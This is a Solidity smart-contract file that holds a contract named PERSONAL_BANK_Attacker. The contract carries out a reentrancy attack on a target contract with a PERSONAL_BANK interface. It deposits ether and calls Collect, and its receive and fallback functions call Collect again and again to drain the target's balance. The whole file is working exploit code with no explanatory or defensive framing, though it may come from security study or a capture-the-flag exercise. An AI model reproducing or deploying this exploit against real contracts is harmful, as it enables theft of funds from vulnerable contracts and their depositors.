// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IPERSONAL_BANK {
    function Deposit() external payable;
    function Collect(uint256 amount) external;
    function SetLogFile(address _log) external;
    function balances(address account) external view returns (uint256);
}

contract PERSONAL_BANK_Attacker {
    IPERSONAL_BANK public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IPERSONAL_BANK(_target);
        maxAttacks = _maxAttacks;
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Deposit{value: msg.value}();
        target.Collect(attackAmount);
    }

    function deposit() external {
        attackAmount = address(this).balance;
        attackCount = 0;
        target.Deposit{value: address(this).balance}();
    }

    function triggerAttack() external {
        target.Collect(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }
}
